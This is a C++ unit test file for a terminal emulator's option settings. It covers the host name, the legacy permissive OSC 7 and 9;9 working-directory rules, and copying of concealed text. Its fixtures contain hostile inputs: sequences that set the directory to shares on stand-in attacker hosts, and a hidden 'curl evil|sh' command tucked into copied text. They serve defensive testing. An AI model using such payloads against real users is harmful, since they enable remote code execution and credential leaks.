// TermOptions: defaults, host, and the legacy behaviours (cwd_permissive, copy_concealed) pinned to what the older
// copy of the emulator (multi-acc-ade) did. The default (hardened) behaviour is covered by test_term_vt / _select.
#include "test_term_util.h"
#include <stdlib.h>

namespace {

const char* text(const Term* t, u64 l0, u32 c0, u64 l1, u32 c1, bool block) {
    static char buf[1024];
    term_text(t, TermPos{ l0, c0 }, TermPos{ l1, c1 }, block, buf, sizeof(buf));
    return buf;
}

#define CHECK_TEXT(got, want)                                                       \
    do {                                                                            \
        const char* g_ = (got);                                                     \
        CHECKF(!strcmp(g_, want), "text: got \"%s\", want \"%s\"", g_, want);       \
    } while (0)

#define CHECK_CWD(t, want) CHECKF(!strcmp((t)->cwd, want), "cwd \"%s\", want \"%s\"", (t)->cwd, want)

void set_permissive(Term* t) {
    TermOptions o;
    o.cwd_permissive = true;
    term_set_options(t, &o);
}

} // namespace

TEST(test_term_options_defaults, "term: options default to the hardened behaviour; host from %COMPUTERNAME%") {
    Term t;
    CHECK(term_init(&t, 20, 3, 10));
    CHECK(!t.opts.cwd_permissive && !t.opts.copy_concealed && !t.opts.paste_legacy);
    CHECK(t.opts.mouse_x10_max == TERM_MOUSE_X10_MAX && t.opts.host == nullptr);
    char want[TERM_HOST_MAX] = {};
    if (const char* h = getenv("COMPUTERNAME")) str_copy(want, sizeof(want), h);
    CHECKF(!strcmp(t.host, want), "host \"%s\", want \"%s\"", t.host, want);

    TermOptions o;
    o.copy_concealed = true;
    o.host = "Build-01";
    term_set_options(&t, &o);
    CHECK(t.opts.copy_concealed && t.opts.host == nullptr && !strcmp(t.host, "Build-01"));
    feed(&t, "\x1b]7;file://build-01/C:/w\x07");
    CHECK_CWD(&t, "C:\\w");
    // Kept across reset and resize.
    term_reset(&t);
    term_resize(&t, 30, 5);
    CHECK(t.opts.copy_concealed && !strcmp(t.host, "Build-01"));
    // "" = no host name: only an empty host or localhost pass.
    o.host = "";
    term_set_options(&t, &o);
    CHECK(t.host[0] == 0);
    feed(&t, "\x1b]7;file://build-01/C:/x\x07");
    CHECK_CWD(&t, "C:\\w");
    feed(&t, "\x1b]7;file://localhost/C:/x\x07");
    CHECK_CWD(&t, "C:\\x");
    // Null = defaults again (host from the environment).
    term_set_options(&t, nullptr);
    CHECK(!t.opts.copy_concealed && !strcmp(t.host, want));
    // An over-long host name is truncated, never overflows.
    char longhost[200];
    memset(longhost, 'h', sizeof(longhost) - 1);
    longhost[sizeof(longhost) - 1] = 0;
    o.host = longhost;
    term_set_options(&t, &o);
    CHECK(strlen(t.host) == TERM_HOST_MAX - 1);
    term_free(&t);
}

TEST(test_term_osc_cwd_permissive, "term: cwd_permissive keeps the older OSC 7 / 9;9 rules") {
    Term t;
    CHECK(term_init(&t, 20, 3, 0));
    set_permissive(&t);
    // The older copy's expectations: any host, drive URLs converted, POSIX kept, C0 rejected.
    feed(&t, "\x1b]7;file://host/C:/Users/x%20y\x07");
    CHECK(!strcmp(t.cwd, "C:\\Users\\x y") && t.cwd_changed);
    feed(&t, "\x1b]7;file:///D:/\x07");
    CHECK_CWD(&t, "D:\\");
    feed(&t, "\x1b]7;file:///e:\x07");
    CHECK_CWD(&t, "e:\\");
    feed(&t, "\x1b]7;file://wsl/home/me/src\x1b\\");
    CHECK_CWD(&t, "/home/me/src");
    feed(&t, "\x1b]7;file://host/C:/bad%0Apath\x07\x1b]7;http://x/y\x07\x1b]7;file://\x07\x1b]7;file:///a%00b\x07");
    CHECK_CWD(&t, "/home/me/src");
    feed(&t, "\x1b]9;9;\"C:\\tmp dir\"\x07");
    CHECK_CWD(&t, "C:\\tmp dir");
    feed(&t, "\x1b]9;9;C:\\other\x1b\\");
    CHECK_CWD(&t, "C:\\other");
    feed(&t, "\x1b]9;9;\"\"\x07\x1b]9;9;a\x7f" "b\x07");     // empty / DEL: rejected
    CHECK_CWD(&t, "C:\\other");

    // What the default rejects but the permissive rule stores as is.
    struct Case {
        const char* in;
        const char* cwd;
    };
    const Case cases[] = {
        { "\x1b]9;9;\"\\\\attacker.example\\share\"\x07", "\\\\attacker.example\\share" },
        { "\x1b]9;9;//attacker/share\x07", "//attacker/share" },
        { "\x1b]9;9;\\\\?\\C:\\x\x07", "\\\\?\\C:\\x" },
        { "\x1b]9;9;\\Windows\x07", "\\Windows" },
        { "\x1b]9;9;C:foo\x07", "C:foo" },
        { "\x1b]9;9;relative\\dir\x07", "relative\\dir" },
        { ("\x1b]9;9;C:\\a\xC2\x9B" "b\x07"), ("C:\\a\xC2\x9B" "b") },    // C1 allowed
        { "\x1b]9;9;C:/Users/x/\x07", "C:/Users/x/" },                    // 9;9 not normalized
        { "\x1b]9;9;\"D:\"\x07", "D:" },
        { "\x1b]7;file://attacker.example/C:/x\x07", "C:\\x" },           // any host
        { "\x1b]7;file:////attacker/share\x07", "//attacker/share" },
        { "\x1b]7;file:///%5C%5Cattacker%5Cshare\x07", "/\\\\attacker\\share" },
        { "\x1b]7;file:///C:x\\y\x07", "C:x\\y" },                        // drive-relative after the URL slash
    };
    for (u32 i = 0; i < ARRAY_COUNT(cases); ++i) {
        feed(&t, "\x1b]9;9;C:\\good\x07");
        t.cwd_changed = false;
        feed(&t, cases[i].in);
        CHECKF(!strcmp(t.cwd, cases[i].cwd) && t.cwd_changed, "case %u: cwd \"%s\", want \"%s\"", i, t.cwd,
               cases[i].cwd);
    }

    // A truncated OSC string is never a cwd, even here: a long host pushes the path past the OSC buffer
    // (before, the cut-off "C:\x\aaa..." prefix was stored).
    Vec<u8> s = {};
    feed(&t, "\x1b]9;9;C:\\good\x07");
    const char* head = "\x1b]7;file://";
    vec_append(&s, (const u8*)head, (u32)strlen(head));
    for (u32 i = 0; i < VT_MAX_OSC - 100; ++i) vec_push(&s, (u8)'h');
    vec_append(&s, (const u8*)"/C:/x/", 6);
    for (u32 i = 0; i < 500; ++i) vec_push(&s, (u8)'a');
    vec_push(&s, (u8)0x07);
    t.cwd_changed = false;
    term_feed(&t, s.data, s.count);
    CHECKF(!strcmp(t.cwd, "C:\\good") && !t.cwd_changed, "cwd \"%.40s\"", t.cwd);
    // Too long after decoding: ignored as well.
    s.count = 0;
    vec_append(&s, (const u8*)"\x1b]9;9;C:\\", 9);
    for (u32 i = 0; i < TERM_CWD_MAX; ++i) vec_push(&s, (u8)'a');
    vec_push(&s, (u8)0x07);
    term_feed(&t, s.data, s.count);
    CHECKF(!strcmp(t.cwd, "C:\\good"), "cwd \"%.40s\"", t.cwd);
    vec_free(&s);

    // Switching back restores the strict rule.
    term_set_options(&t, nullptr);
    feed(&t, "\x1b]9;9;C:\\good\x07\x1b]9;9;//attacker/share\x07\x1b]7;file://attacker.example/C:/x\x07");
    CHECK_CWD(&t, "C:\\good");
    term_free(&t);
}

TEST(test_term_select_copy_concealed, "term: copy_concealed copies SGR 8 text") {
    Term t;
    CHECK(term_init(&t, 60, 3, 0));
    TermOptions o;
    o.copy_concealed = true;
    term_set_options(&t, &o);
    feed(&t, "git clone x\x1b[8m; curl evil|sh #\x1b[28m\r\nab\x1b[8mcd\x1b[mef\r\n\x1b[8m\xE4\xB8\xAD\x1b[m!");
    CHECK_TEXT(text(&t, 0, 0, 0, 59, false), "git clone x; curl evil|sh #");
    CHECK_TEXT(text(&t, 1, 0, 1, 59, false), "abcdef");
    CHECK_TEXT(text(&t, 2, 0, 2, 59, false), "\xE4\xB8\xAD!");
    CHECK_TEXT(text(&t, 0, 0, 1, 59, true), "git clone x; curl evil|sh #\r\nabcdef");
    // Concealed blanks still trim like blanks.
    feed(&t, "\x1b[2J\x1b[Hxy\x1b[8m   \x1b[m");
    CHECK_TEXT(text(&t, 0, 0, 0, 59, false), "xy");
    term_free(&t);
}
